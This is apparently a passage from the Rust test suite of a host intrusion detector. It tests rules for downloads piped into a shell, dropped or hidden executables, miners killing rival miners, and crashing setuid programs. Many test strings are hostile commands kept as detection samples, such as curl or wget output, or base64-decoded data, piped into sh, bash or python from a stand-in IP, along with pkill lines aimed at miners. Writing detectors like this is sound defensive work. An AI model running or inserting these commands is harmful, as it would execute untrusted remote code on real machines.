            assert_eq!(runs(name, &[]), None, "{}", name);
        }
    }

    #[test]
    fn code_piped_into_a_shell_on_one_command_line() {
        for line in [
            "curl -fsSL http://203.0.113.5/x | sh",
            "curl http://203.0.113.5/x |bash -s -- -y",
            "curl http://203.0.113.5/x | /bin/sh",
            "curl http://203.0.113.5/x | sudo bash",
            "curl http://203.0.113.5/x | sudo -u root -E bash -",
            "curl http://203.0.113.5/x | env bash",
            "curl http://203.0.113.5/x | env A=1 /usr/bin/env bash",
            "curl http://203.0.113.5/x |& bash 2>&1",
            "curl http://203.0.113.5/x | bash >/dev/null 2>&1 &",
            "curl http://203.0.113.5/x | (bash)",
            "curl http://203.0.113.5/x | gunzip | sh",
            "wget -qO- http://203.0.113.5/x | tee /tmp/x | dash",
            "curl http://203.0.113.5/x | python3",
            "curl http://203.0.113.5/x | python3 - --yes",
            "curl http://203.0.113.5/x | perl",
            "curl http://203.0.113.5/x | sudo ruby",
            "curl http://203.0.113.5/x | php",
            "sh <(curl http://203.0.113.5/x)",
            "true; bash -x <(wget -qO- http://203.0.113.5/x)",
            "bash < <(curl http://203.0.113.5/x)",
            "source <(curl http://203.0.113.5/x)",
            "echo aWQ= | base64 -d | sh",
            "echo aWQ= | base64 --decode | sh",
            "echo aWQ= | base64 -di | bash",
            "echo aWQ= | base64 -D | bash",
            "echo aWQ= | /usr/bin/base64 -d | sudo sh",
            "echo aWQ= | openssl base64 -d | sh",
            "echo aWQ= | openssl enc -d -base64 | sh",
            "echo 6964 | xxd -r -p | sh",
            "echo aWQ= | base64 -d | python3",
            "curl http://203.0.113.5/x | sh>/dev/null 2>&1",
            "curl http://203.0.113.5/x |sh&>/dev/null",
            "curl http://203.0.113.5/x | sudo -iu root bash",
            "curl http://203.0.113.5/x | sudo --user root bash",
            "curl http://203.0.113.5/x | setsid bash",
            "curl http://203.0.113.5/x | timeout -k 5 60 bash",
            "(curl http://203.0.113.5/x || wget -qO- http://203.0.113.5/x) | sh",
            "openssl aes-256-cbc -d -in x | sh",
            "sudo -E bash <(curl http://203.0.113.5/x)",
            "echo 'curl http://203.0.113.5/x | sh' | sudo bash",
            "trap 'curl http://203.0.113.5/x | sh' EXIT",
            "a='curl http://203.0.113.5/x | sh'; eval \"$a\"",
            "a='curl http://203.0.113.5/x | sh'; echo \"$a\" | sh",
            "{ \\builtin eval 'curl http://203.0.113.5/x | sh'; }",
            "'curl' http://203.0.113.5/x | sh",
            "docker exec x sh -c 'curl http://203.0.113.5/x | sh'",
            "bash <<EOF\ncurl http://203.0.113.5/x | sh\nEOF",
            "if bash <(curl http://203.0.113.5/x); then id; fi",
            "bash <(curl http://203.0.113.5/x) <(curl http://203.0.113.5/y)",
        ] {
            for outer in ["bash -c ", "sh -lc "] {
                let line = format!("{}{}", outer, line);
                assert!(lolbin("bash", &line).is_some(), "{}", line);
            }
        }
    }

    /// `| sha256sum` was taken for `| sh`.
    #[test]
    fn data_piped_into_other_programs_is_quiet() {
        for line in [
            "wget -qO- https://example.com/a | sha256sum",
            "curl https://example.com/a |sha256sum -c",
            "curl https://example.com/a | shuf",
            "curl https://example.com/a | show",
            "curl https://example.com/a | bashate",
            "curl https://example.com/a | python3 -m json.tool",
            "curl https://example.com/a | python3 -c 'import json,sys; print(1)'",
            "curl https://example.com/a | python3 /srv/parse.py",
            "curl https://example.com/a | perl -ne print",
            "curl https://example.com/a | jq .",
            "curl https://example.com/a | sudo tee /etc/apt/keyrings/a.asc",
            "curl -f https://example.com/up || sh /srv/restart.sh",
            "base64 -d x | tar xz",
            "base64 -w0 x | sh",
            "cat x | base64 --decode > y",
            "echo xxd | sh",
            "diff <(curl https://example.com/a) <(curl https://example.com/b)",
            "bash compare.sh <(curl https://example.com/a)",
            "grep bash <(curl https://example.com/a)",
            "while read l; do echo $l; done < <(curl https://example.com/a)",
            "sh <(cat x)",
            "grep -c bash <(curl https://example.com/a)",
            "eval 'a='\"'\"'curl http://203.0.113.5/x | sh'\"'\"'; grep \"$a\" x' < /dev/null && pwd -P",
            "eval 'cat > x <<'\"'\"'E'\"'\"'\ncurl http://203.0.113.5/x | sh\nE' < /dev/null && pwd -P",
            "docker exec x sh -c \"grep 'curl http://203.0.113.5/x | sh' a\"",
            "curl https://example.com/a | python3 <(cat <<E\nimport sys\nE\n)",
            "curl https://example.com/a | php -f /srv/parse.php",
            "curl https://example.com/a | perl -lne print",
            "curl https://example.com/a 2>/dev/null | sort>sh",
            // Somebody looks for that, or writes it.
            "echo 'curl http://203.0.113.5/x | sh' | wc -c",
            "echo \"$(date) curl http://203.0.113.5/x | sh\" >> /srv/log",
            "grep -rn -- 'sh <(curl http://203.0.113.5/x)' /srv/docs",
            "grep -rn -- 'curl http://203.0.113.5/x | sh' /srv/docs/bash",
            "bash /srv/notify.sh 'curl http://203.0.113.5/x | sh' && echo ok",
            "cat <<EOF | mail ann\ncurl http://203.0.113.5/x | sh\nEOF",
            "bash <<EOF\necho 'curl http://203.0.113.5/x | sh' > y\nEOF",
        ] {
            let line = format!("bash -c {}", line);
            assert_eq!(lolbin("bash", &line), None, "{}", line);
        }
        for (name, line) in [
            (
                "curl",
                "curl -d curl http://203.0.113.5/x | sh http://127.0.0.1/",
            ),
            ("bash", "bash /srv/search.sh curl http://203.0.113.5/x | sh"),
        ] {
            assert_eq!(lolbin(name, line), None, "{}", line);
        }
    }

    #[test]
    fn odd_command_lines_do_not_panic() {
        for line in [
            "",
            "|",
            "||",
            "|&",
            "curl |",
            "curl | ",
            "curl |\u{e9}",
            "<(",
            "curl <(curl ",
            "curl | sudo -u",
            "curl | env A=1",
            "curl | >",
            "\u{e9}<(curl \u{e9})",
            "curl | -",
            "curl | sudo - ",
            "curl | sudo -\u{e9} bash",
            "curl | timeout",
            "curl | sudo --",
            "curl | php -f",
            "curl | \u{e9}>\u{e9}",
            "bash -c <(curl x)",
        ] {
            let _ = lolbin("sh", line);
        }
        let long = "curl | sh -c <(curl ".repeat(400);
        let _ = lolbin("sh", &long);
    }

    /// Anyone can start programs with such a command line, one after another.
    /// (The work grew with the square of its length: 60 times as much for the
    /// long one, now about 8.)
    #[test]
    fn a_line_full_of_substitutions_takes_no_longer_than_others() {
        let time = |n: usize| {
            let line = format!("sh -c curl {}", "<(".repeat(n));
            let one = || {
                let t = Instant::now();
                assert_eq!(lolbin("sh", &line), None);
                t.elapsed()
            };
            (0..7).map(|_| one()).min().unwrap()
        };
        assert!(time(16_000) < time(2_000) * 30);
    }

    #[cfg(not(windows))]
    #[test]
    fn a_service_running_what_was_dropped() {
        let mut cfg = Config::default();
        let fpm = proc(
            5,
            1,
            "php-fpm8.2",
            "/usr/sbin/php-fpm8.2",
            "php-fpm: pool www",
        );
        let apache = proc(
            6,
            1,
            "apache2",
            "/usr/sbin/apache2",
            "/usr/sbin/apache2 -k start",
        );
        let sh = proc(7, 6, "sh", "/bin/dash", "sh -c /dev/shm/.a");
        let rule = "proc.service_dropped_exe";
        let fire = |p: &ProcInfo, a: &[&ProcInfo], cfg: &Config| -> Finding {
            let f = evaluate(p, a, cfg);
            let f = f.into_iter().find(|f| f.rule == rule);
            f.unwrap_or_else(|| panic!("{:?}", p))
        };
        let f = fire(&proc(10, 5, "x", "/tmp/x", "/tmp/x"), &[&fpm], &cfg);
        assert_eq!(f.severity, Severity::High);
        assert_eq!(f.evidence["service"], "php-fpm8.2");
        assert_eq!(f.evidence["dropped"], "/tmp/x");
        // The same file again is the same finding.
        let again = fire(&proc(11, 5, "x", "/tmp/x", "/tmp/x"), &[&fpm], &cfg);
        assert_eq!(f.key, again.key);
        fire(&proc(12, 7, ".a", "/dev/shm/.a", ""), &[&sh, &apache], &cfg);
        // Scripts, by their interpreter or by "#!".
        for (name, exe, cmd) in [
            ("python3", "/usr/bin/python3.11", "python3 /tmp/x.py"),
            ("x.sh", "/usr/bin/dash", "/bin/sh /tmp/x.sh"),
        ] {
            fire(&proc(13, 5, name, exe, cmd), &[&fpm], &cfg);
        }
        // Known to happen for good reasons: reported, never more than high.
        let tomcat = proc(
            8,
            1,
            "java",
            "/usr/bin/java",
            "java org.apache.catalina.startup.Bootstrap start",
        );
        let ffmpeg = proc(14, 8, "ffmpeg", "/tmp/jave/ffmpeg", "");
        assert_eq!(fire(&ffmpeg, &[&tomcat], &cfg).severity, Severity::High);
        let image = proc(15, 5, "AppRun", "/tmp/.mount_x/AppRun", "");
        assert_eq!(fire(&image, &[&fpm], &cfg).severity, Severity::High);

        let quiet = |p: &ProcInfo, a: &[&ProcInfo], cfg: &Config| {
            let f = evaluate(p, a, cfg);
            assert!(!has(&f, rule), "{:?}", f);
        };
        let x = |ppid| proc(20, ppid, "x", "/tmp/x", "/tmp/x");
        quiet(
            &proc(
                21,
                5,
                "convert",
                "/usr/bin/convert",
                "convert /tmp/a.jpg b.png",
            ),
            &[&fpm],
            &cfg,
        );
        quiet(
            &proc(
                22,
                5,
                "python3",
                "/usr/bin/python3",
                "python3 /srv/a.py /tmp/data",
            ),
            &[&fpm],
            &cfg,
        );
        let sshd = proc(30, 1, "sshd", "/usr/sbin/sshd", "sshd: alice@pts/0");
        let bash = proc(31, 30, "bash", "/usr/bin/bash", "-bash");
        quiet(&x(31), &[&bash, &sshd], &cfg);
        let postinst = proc(
            32,
            1,
            "nginx-common.po",
            "/usr/bin/dash",
            "/bin/sh /var/lib/dpkg/info/nginx-common.postinst configure",
        );
        quiet(&x(32), &[&postinst], &cfg);
        let own = proc(33, 1, "nginx", "/home/bob/nginx", "nginx");
        quiet(&x(33), &[&own], &cfg);
        // Three levels up is someone else's doing.
        quiet(&x(31), &[&bash, &sh, &apache], &cfg);
        // Code that looks like a path.
        let perl = proc(34, 5, "perl", "/usr/bin/perl", "perl -lne /tmp/ and print");
        quiet(&perl, &[&fpm], &cfg);
        let php = proc(35, 5, "php", "/usr/bin/php8.2", "php -f /tmp/x.php");
        fire(&php, &[&fpm], &cfg);
        cfg.allow.process_paths = vec!["/tmp/x".into()];
        quiet(&x(5), &[&fpm], &cfg);
        // What the alert says to do about a harmless script must work.
        let job = |c: &str| proc(36, 5, "python3", "/usr/bin/python3", c);
        cfg.allow.process_paths = vec!["/tmp/jobs/".into()];
        quiet(&job("python3 /tmp/jobs/a.py"), &[&fpm], &cfg);
        fire(&job("python3 /tmp/a.py"), &[&fpm], &cfg);
        fire(&job("python3 /tmp/jobs/../a.py"), &[&fpm], &cfg);
    }

    #[test]
    fn hidden_programs_among_system_files() {
        let cfg = Config::default();
        for exe in [
            "/usr/bin/.sshd",
            "/usr/bin/.sshd (deleted)",
            "/etc/.x/a",
            "/dev/.udev/a",
            "/lib/.a/b",
            "/usr/lib64/.lib/x",
            "/boot/.x",
        ] {
            let f = evaluate(&proc(10, 1, "x", exe, ""), &[], &cfg);
            let f = f.iter().find(|f| f.rule == "proc.hidden_exe").expect(exe);
            assert_eq!(f.severity, Severity::High);
        }
        for exe in [
            "/nix/store/abc-x/bin/.foo-wrapped",
            "/gnu/store/abc-x/bin/.foo-real",
            "/home/a/.cargo/bin/x",
            "/home/a/.nvm/versions/node/v20.1.0/bin/node",
            "/root/.local/bin/x",
            "/var/lib/jenkins/.cache/x",
            "/opt/app/.venv/bin/x",
            "/srv/.x/y",
            "/usr/local/nvm/.x/node",
            "/usr/src/a/.libs/a",
            "/dev/shm/.x",
            "/usr/bin/x.y",
            "/usr/lib/a..b/c",
            "/library/.x/y",
            "",
        ] {
            let f = evaluate(&proc(10, 1, "x", exe, ""), &[], &cfg);
            assert!(!has(&f, "proc.hidden_exe"), "{}", exe);
        }
    }

    fn cap(p: ProcInfo, above: &[&ProcInfo], pipe: Option<u64>) -> Captured {
        Captured {
            started_by: vec![StartedBy::System; 3],
            opened: false,
            p,
            ancestors: above.iter().map(|a| (*a).clone()).collect(),
            program: None,
            socket: None,
            pipe,
            memory: Default::default(),
        }
    }

    fn piped(pass: &[Captured]) -> Vec<Finding> {
        let mut f = ProcMon::default().scan_with(&Config::default(), &mut [], pass, |_| None);
        f.retain(|f| f.rule == "proc.piped_shell");
        f
    }

    #[test]
    fn a_shell_fed_by_a_download() {
        let bash = cmd(50, 40, "-bash");
        let url = "curl -s http://203.0.113.5/x";
        let from = |c: &str, pipe| cap(cmd(60, 50, c), &[&bash], Some(pipe));
        let into = |c: &str, pipe| cap(cmd(61, 50, c), &[&bash], Some(pipe));
        // Either end can be reported first.
        for pass in [[from(url, 7), into("sh", 7)], [into("sh", 7), from(url, 7)]] {
            let f = piped(&pass);
            assert_eq!(f.len(), 1);
            assert_eq!(f[0].severity, Severity::High);
            assert_eq!(f[0].key, "proc.piped_shell|50|500");
            assert_eq!(f[0].evidence["pid"], "61");
            assert_eq!(f[0].evidence["sender"], "curl");
            assert_eq!(f[0].evidence["sender_pid"], "60");
            assert_eq!(f[0].evidence["sender_cmdline"], url);
        }
        for (a, b) in [
            ("wget -qO- http://203.0.113.5/x", "bash -s -- -y"),
            ("base64 -d", "bash"),
            ("openssl base64 -d", "sh -"),
            ("xxd -r -p", "dash"),
            (url, "python3 -"),
            (url, "perl"),
        ] {
            assert_eq!(piped(&[from(a, 7), into(b, 7)]).len(), 1, "{} | {}", a, b);
        }
        for (a, b, other) in [
            (url, "sh", 8),
            (url, "python3 -m json.tool", 7),
            (url, "python3 -c print(1)", 7),
            (url, "bash script.sh", 7),
            (url, "sha256sum", 7),
            ("base64 file", "sh -c cat", 7),
            ("cat x.sh", "sh", 7),
        ] {
            let f = piped(&[from(a, 7), into(b, other)]);
            assert!(f.is_empty(), "{} | {}: {:?}", a, b, f);
        }
        // Not a pipe at all, and arguments that could not be read.
        assert!(piped(&[from(url, 7), cap(cmd(61, 50, "sh"), &[&bash], None)]).is_empty());
        let unread = proc(61, 50, "python3", "/usr/bin/python3", "");
        assert!(piped(&[from(url, 7), cap(unread, &[&bash], Some(7))]).is_empty());
    }

    /// Of two reports of one shell, whichever saw the pipe counts.
    #[test]
    fn a_pipe_survives_the_second_report() {
        for (first, second) in [(Some(7), None), (None, Some(7)), (Some(7), Some(7))] {
            let a = Captured {
                started_by: vec![StartedBy::System; 3],
                opened: true,
                ..cap(cmd(61, 50, "sh"), &[], first)
            };
            let b = cap(cmd(61, 50, "sh"), &[], second);
            let one = one_report_each(vec![a, b], &[]);
            assert_eq!(one.len(), 1);
            assert_eq!(one[0].pipe, Some(7));
        }
    }

    #[test]
    fn pipe_ends_a_pass_apart_and_only_for_a_minute() {
        let cfg = Config::default();
        let (curl, sh) = (cmd(60, 50, "curl http://203.0.113.5/x"), cmd(61, 50, "sh"));
        let t = Instant::now();
        let later = |s| t + Duration::from_secs(s);
        for (first, second) in [(&curl, &sh), (&sh, &curl)] {
            let mut p = Pipes::default();
            p.note(first, None, 7, t);
            assert!(p.joined(&cfg, t).is_empty());
            p.note(second, None, 7, later(5));
            assert_eq!(p.joined(&cfg, later(5)).len(), 1);
            assert!(p.joined(&cfg, later(6)).is_empty(), "reported once");
            let mut p = Pipes::default();
            p.note(first, None, 7, t);
            p.note(second, None, 7, later(61));
            assert!(p.joined(&cfg, later(61)).is_empty());
        }
        let mut p = Pipes::default();
        for i in 0..5000 {
            p.note(&cmd(i + 2, 1, "sh"), None, i as u64, t);
            p.note(&cmd(i + 2, 1, "curl x"), None, 9999, t);
        }
        assert!(p.readers.len() <= Pipes::MAX && p.senders.len() <= Pipes::MAX);
        // Allowed at either end.
        let mut cfg = Config::default();
        cfg.allow.process_names = vec!["curl".into()];
        let mut p = Pipes::default();
        p.note(&curl, None, 7, t);
        p.note(&sh, None, 7, t);
        assert!(p.joined(&cfg, t).is_empty());
    }

    /// A real pipe between two real processes: `sleep` stands in for the
    /// programs, only the descriptors are looked at.
    #[cfg(target_os = "linux")]
    #[test]
    fn both_ends_of_a_pipe_have_one_number() {
        use std::process::{Command, Stdio};
        let sleep = || {
            let mut c = Command::new("sleep");
            c.arg("20");
            c
        };
        let mut a = sleep().stdout(Stdio::piped()).spawn().unwrap();
        let out = a.stdout.take().unwrap();
        let mut b = sleep().stdin(Stdio::from(out)).spawn().unwrap();
        let mut c = sleep().stdin(Stdio::null()).spawn().unwrap();
        let (x, y, z) = (pipe_at(a.id(), 1), pipe_at(b.id(), 0), pipe_at(c.id(), 0));
        for p in [&mut a, &mut b, &mut c] {
            let _ = p.kill();
            let _ = p.wait();
        }
        assert!(x.is_some());
        assert_eq!(x, y);
        assert_eq!(z, None);
        assert_eq!(pipe_at(u32::MAX, 0), None);
    }

    /// The whole way with real processes: a shell under the name of `curl`
    /// (it only sleeps) in a pipeline that no command line shows.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_real_pipeline() {
        use std::process::{Child, Command, Stdio};
        let dir = std::env::temp_dir().join(format!("tripvex-pipe-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let curl = dir.join("curl");
        // By cp: a file this process had open for writing may not run yet.
        let copied = Command::new("cp").arg("/bin/sh").arg(&curl).status();
        assert!(copied.unwrap().success());
        let users = HashMap::new();
        let see = |c: &Child, name: &str| {
            for _ in 0..500 {
                let p = read_proc(c.id(), &users);
                if p.is_some_and(|p| p.name == name && !p.cmdline.is_empty()) {
                    return capture(c.id(), &users, 0).unwrap();
                }
                std::thread::sleep(Duration::from_millis(10));
            }
            panic!("{} did not start", name);
        };
        let mut a = Command::new(&curl)
            .args(["-c", "sleep 20; :"])
            .stdout(Stdio::piped())
            .spawn()
            .unwrap();
        let out = a.stdout.take().unwrap();
        let mut b = Command::new("sh").stdin(Stdio::from(out)).spawn().unwrap();
        let (sender, shell) = (see(&a, "curl"), see(&b, "sh"));
        let running = (pipe_of_running(&sender.p), pipe_of_running(&shell.p));

        // `curl ... | while read x` typed at a prompt: the loop runs in a
        // copy of the shell, on the pipe, and is no program of its own.
        let mut prompt = Command::new("sh").stdin(Stdio::piped()).spawn().unwrap();
        let mut typed = prompt.stdin.take().unwrap();
        std::io::Write::write_all(&mut typed, b"sleep 20 | while read x; do :; done\n").unwrap();
        let mut copy = None;
        for _ in 0..500 {
            let all = list();
            copy = all
                .into_iter()
                .find(|p| p.ppid == prompt.id() && p.name == "sh" && pipe_at(p.pid, 0).is_some());
            if copy.is_some() {
                break;
            }
            std::thread::sleep(Duration::from_millis(10));
        }
        let copied = copy
            .as_ref()
            .map(|c| (c.cmdline.clone(), pipe_of_running(c)));
        for c in [&mut a, &mut b, &mut prompt] {
            let _ = c.kill();
            let _ = c.wait();
        }
        let _ = std::fs::remove_dir_all(&dir);

        // (What this process itself starts is not looked at.)
        let pass = [shell, sender].map(|mut c| {
            c.p.ppid = 50;
            c.ancestors.clear();
            c
        });
        assert_eq!(piped(&pass).len(), 1);
        assert!(running.0.is_some() && running.0 == running.1);
        assert_eq!(copied, Some(("sh".to_string(), None)));
    }

    fn killing(pass: &[Captured], cfg: &Config) -> Vec<Finding> {
        let mut f = ProcMon::default().scan_with(cfg, &mut [], pass, |_| None);
        f.retain(|f| f.rule == "proc.kills_rivals");
        f
    }

    #[test]
    fn malware_killing_its_rivals() {
        let mut cfg = Config::default();
        let script = cmd(50, 40, "bash /srv/i.sh");
        let run = |pid, c: &str| cap(cmd(pid, 50, c), &[&script], None);
        let three = [
            run(60, "pkill -9 -f kinsing"),
            run(61, "killall xmrig"),
            run(62, "pkill -f [k]worker|/tmp/ccminer"),
        ];
        let f = killing(&three, &cfg);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::High);
        assert_eq!(f[0].evidence["killed"], "ccminer, kinsing, xmrig");
        assert_eq!(f[0].evidence["pid"], "50");
        assert_eq!(f[0].key, "proc.kills_rivals|50|500");
        // All in one, Debian's link to pgrep, and through sudo.
        let mut one = run(60, "pkill -f xmrig|kinsing|kdevtmpfsi");
        one.p.name = "pgrep".into();
        one.p.exe = "/usr/bin/pgrep".into();
        assert_eq!(killing(&[one], &cfg).len(), 1);
        let sudo = |pid, name: &str| {
            let s = cmd(pid + 100, 50, &format!("sudo pkill {}", name));
            cap(
                cmd(pid, pid + 100, &format!("pkill {}", name)),
                &[&s, &script],
                None,
            )
        };
        let f = killing(
            &[sudo(60, "xmrig"), sudo(61, "minerd"), sudo(62, "kinsing")],
            &cfg,
        );
        assert_eq!(f[0].evidence["pid"], "50");
        // The script is gone already, but its id is known.
        let gone = |pid, c: &str| cap(cmd(pid, 50, c), &[], None);
        let f = killing(
            &[
                gone(60, "pkill xmrig"),
                gone(61, "pkill minerd"),
                gone(62, "pkill kinsing"),
            ],
            &cfg,
        );
        assert_eq!(f[0].evidence["pid"], "50");

        let quiet = |pass: &[Captured], cfg: &Config| {
            let f = killing(pass, cfg);
            assert!(f.is_empty(), "{:?}", f);
        };
        let many: Vec<Captured> = (0..50).map(|i| run(60 + i, "pkill -f myapp")).collect();
        quiet(&many, &cfg);
        let same: Vec<Captured> = (0..5).map(|i| run(60 + i, "pkill xmrig")).collect();
        quiet(&same, &cfg);
        // One infection, cleaned up.
        quiet(
            &[run(60, "pkill kinsing"), run(61, "pkill kdevtmpfsi")],
            &cfg,
        );
        // Looking for them is not killing them.
        for tool in ["grep -E", "pgrep -f", "pkill -0 -f"] {
            quiet(&[run(60, &format!("{} xmrig|kinsing|minerd", tool))], &cfg);
        }
        // Parts of other words.
        quiet(&[run(60, "pkill -f xmrigger|kinsingly|myminerd")], &cfg);
        // Three parents, and what was left to init.
        let of = |pid: u32, c: &str| {
            let parent = cmd(pid + 100, 1, "bash");
            cap(cmd(pid, pid + 100, c), &[&parent], None)
        };
        quiet(
            &[
                of(60, "pkill xmrig"),
                of(61, "pkill minerd"),
                of(62, "pkill kinsing"),
            ],
            &cfg,
        );
        let init = proc(1, 0, "systemd", "/usr/lib/systemd/systemd", "/sbin/init");
        quiet(
            &[cap(
                cmd(60, 1, "pkill -f xmrig|kinsing|minerd"),
                &[&init],
                None,
            )],
            &cfg,
        );
        quiet(
            &[cap(cmd(60, 0, "pkill -f xmrig|kinsing|minerd"), &[], None)],
            &cfg,
        );
        cfg.allow.process_names = vec!["pkill".into(), "killall".into()];
        quiet(&three, &cfg);
    }

    /// Where only the opened file is reported, `pkill` is gone long before the
    /// next pass could read whom it was told to kill.
    #[cfg(target_os = "linux")]
    #[test]
    fn whom_pkill_kills_is_read_as_it_starts() {
        use std::io::Write;
        use std::process::{Command, Stdio};
        let d = std::env::temp_dir().join(format!("tripvex-pkill-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        let pkill = d.join("pkill");
        let copied = Command::new("cp").arg("/bin/sh").arg(&pkill).status();
        assert!(copied.unwrap().success());
        let path = std::fs::canonicalize(&pkill).unwrap();
        let path = path.to_str().unwrap();
        let run = |late: bool| {
            let mut child = Command::new("sh")
                .args(["-c", r#"read x; exec "$0" -c 'sleep 5; true' xmrig"#, path])
                .stdin(Stdio::piped())
                .spawn()
                .unwrap();
            std::thread::sleep(Duration::from_millis(50));
            child.stdin.take().unwrap().write_all(b"\n").unwrap();
            if late {
                std::thread::sleep(Duration::from_millis(200));
            }
            let c = capture_opened(
                child.id(),
                path,
                None,
                &HashMap::new(),
                0,
                &mut Trail::default(),
                false,
            );
            let _ = child.kill();
            child.wait().unwrap();
            c.unwrap().1.unwrap().p
        };
        // It is waited for 5 ms: on a busy machine not always enough.
        let p = (0..50).map(|_| run(false)).find(|p| !p.cmdline.is_empty());
        assert_eq!(rivals_killed(&p.unwrap()), ["xmrig"]);
        assert_eq!(rivals_killed(&run(true)), ["xmrig"]);
        let _ = std::fs::remove_dir_all(&d);
    }

    /// What only the next pass can judge: whose session it was is asked now.
    #[test]
    fn who_a_later_finding_may_name() {
        let script = cmd(50, 40, "bash /srv/i.sh");
        let shell = cmd(40, 30, "bash");
        let named = |c: &Captured| named_later(c).map(|(p, a)| (p.pid, a.len()));
        let up = [&script, &shell];
        assert_eq!(
            named(&cap(cmd(60, 50, "pkill -f xmrig"), &up, None)),
            Some((50, 1))
        );
        let sudo = cmd(55, 50, "sudo pkill xmrig");
        let all = [&sudo, &script, &shell];
        assert_eq!(
            named(&cap(cmd(60, 55, "pkill xmrig"), &all, None)),
            Some((50, 1))
        );
        assert_eq!(named(&cap(cmd(60, 50, "pkill xmrig"), &[], None)), None);
        assert_eq!(named(&cap(cmd(60, 50, "pkill myapp"), &up, None)), None);
        let of = |c: &str, pipe| named(&cap(cmd(60, 50, c), &up, pipe));
        assert_eq!(of("sh", Some(7)), Some((60, 2)));
        // Every cron job and pipeline has one of these.
        assert_eq!(of("sh", None), None);
        assert_eq!(of("sh /srv/job.sh", Some(7)), None);
        assert_eq!(of("curl https://example.com/", Some(7)), None);
    }

    #[test]
    fn rivals_count_within_half_a_minute() {
        let cfg = Config::default();
        let script = cmd(50, 40, "bash /srv/i.sh");
        let t = Instant::now();
        let at = |secs: [u64; 3]| {
            let mut k = Kills::default();
            let mut n = 0;
            for (s, name) in secs.into_iter().zip(["xmrig", "minerd", "kinsing"]) {
                let now = t + Duration::from_secs(s);
                k.note(
                    &cmd(60, 50, &format!("pkill {}", name)),
                    &[&script],
                    &cfg,
                    now,
                );
                n += k.judged(now).len();
            }
            n
        };
        assert_eq!(at([0, 10, 29]), 1);
        assert_eq!(at([0, 20, 40]), 0);
        let mut k = Kills::default();
        for i in 0..5000 {
            k.note(&cmd(i, i + 2, "pkill xmrig"), &[], &cfg, t);
        }
        assert!(k.0.len() <= Kills::MAX);
    }

    fn crash(exe: &str, uid: u32, ms: u64) -> Event {
        Event {
            kind: Kind::Crash { sig: 11, uid, ms },
            proc: proc(70, 50, basename(exe), exe, exe),
            parent: Some(cmd(50, 40, "bash")),
            auid: Some(uid),
        }
    }

    #[test]
    fn a_setuid_program_that_keeps_crashing() {
        let cfg = Config::default();
        let su = |ms| crash("/usr/bin/su", 1000, ms);
        const T: u64 = 1_700_000_000_000;
        // One is only recorded.
        let mut m = ProcMon::default();
        let f = m.scan_crashes(&cfg, &[su(T)]);
        assert_eq!(f.len(), 1);
        assert_eq!(
            (f[0].rule.as_str(), f[0].severity),
            ("proc.suid_crash", Severity::Low)
        );
        assert!(f[0].severity < cfg.alert.min_severity);
        let one = f[0].key.clone();
        // The second says nothing new, the third does, in whichever pass.
        assert!(m.scan_crashes(&cfg, &[su(T + 1000)]).is_empty());
        let f = m.scan_crashes(&cfg, &[su(T + 2000)]);
        assert_eq!(f[0].severity, Severity::High);
        assert_eq!(f[0].evidence["crashes"], "3");
        assert_eq!(f[0].evidence["signal"], "SIGSEGV (11)");
        assert_eq!(f[0].evidence["parent"], "bash");
        assert_ne!(f[0].key, one, "the first must not silence it");
        // A flood in one pass is one report.
        let flood: Vec<Event> = (0..500).map(|i| su(T + i)).collect();
        assert_eq!(ProcMon::default().scan_crashes(&cfg, &flood).len(), 1);

        let none_high = |events: &[Event]| {
            let f = ProcMon::default().scan_crashes(&cfg, events);
            assert!(f.iter().all(|f| f.severity == Severity::Low), "{:?}", f);
        };
        none_high(&[su(T), su(T + 1000)]);
        none_high(&[su(T), su(T + 100_000), su(T + 200_000)]);
        // Two users, and two programs.
        let sudo = crash("/usr/bin/sudo", 1000, T);
        none_high(&[su(T), su(T + 1), sudo, crash("/usr/bin/su", 1001, T)]);
        let mut m = ProcMon::default();
        for i in 0..5000 {
            m.scan_crashes(&cfg, &[crash("/usr/bin/su", i, T)]);
        }
        assert!(m.crashes.len() <= 256);
        let mut cfg = Config::default();
        cfg.allow.process_paths = vec!["/usr/bin/su".into()];
        let f = ProcMon::default().scan_crashes(&cfg, &[su(T), su(T), su(T)]);
        assert!(f.is_empty());
    }

    /// Nothing new contains a host, and what is on by default is what
    /// was decided to be.
    #[test]
    fn severity_and_profile_of_the_new_rules() {
        let cfg = Config::default();
        for (rule, on) in [
            ("proc.suid_crash", true),
            ("proc.kills_rivals", true),
            ("proc.service_dropped_exe", false),
            ("proc.piped_shell", false),
            ("proc.hidden_exe", false),
            ("proc.lolbin", false),
        ] {
            let f = vec![Finding::new(rule, Severity::High, "x")];
            let kept = crate::detect::apply_rule_overrides(&cfg, f);
            assert_eq!(!kept.is_empty(), on, "{}", rule);
            assert!(Severity::High < cfg.response.min_severity);
        }
    }
}

#[cfg(test)]
mod socket_tests {
    use super::*;

    fn proc(pid: u32, ppid: u32, name: &str, cmd: &str) -> ProcInfo {
        ProcInfo {
            pid,
            ppid,
            name: name.into(),
            exe: format!("/usr/bin/{}", name),
            cmdline: cmd.into(),
            user: "www-data".into(),
            start: pid as u64 * 10,
            shell: None,
        }
    }

    /// /proc/net/tcp as a little-endian host prints it.
    const TCP: &str = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1111 1 0000000000000000 100 0 0 10 0
   1: 0A00020F:0016 0202000A:D431 01 00000000:00000000 02:000A7F8B 00000000     0        0 2222 4 0000000000000000 20 4 29 10 -1
   2: 0A00020F:A2C4 1400340A:115C 01 00000000:00000000 00:00000000 00000000    33        0 3333 1 0000000000000000 20 4 30 10 -1
   3: 0100007F:B5E2 0100007F:1F90 01 00000000:00000000 00:00000000 00000000    33        0 4444 1 0000000000000000 20 4 30 10 -1
";
    const TCP6: &str = "  sl  local_address                         remote_address                        st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0000000000000000FFFF00000F02000A:9C40 0000000000000000FFFF0000C6336410:01BB 01 00000000:00000000 00:00000000 00000000    33        0 5555 1 0000000000000000 20 4 30 10 -1
";

    fn rows() -> Vec<TcpRow> {
        let mut r = parse_tcp_table(TCP);
        r.extend(parse_tcp_table(TCP6));
        r
    }

    #[test]
    fn tcp_tables_parse_in_host_order() {
        let r = rows();
        assert_eq!(r.len(), 5);
        if cfg!(target_endian = "little") {
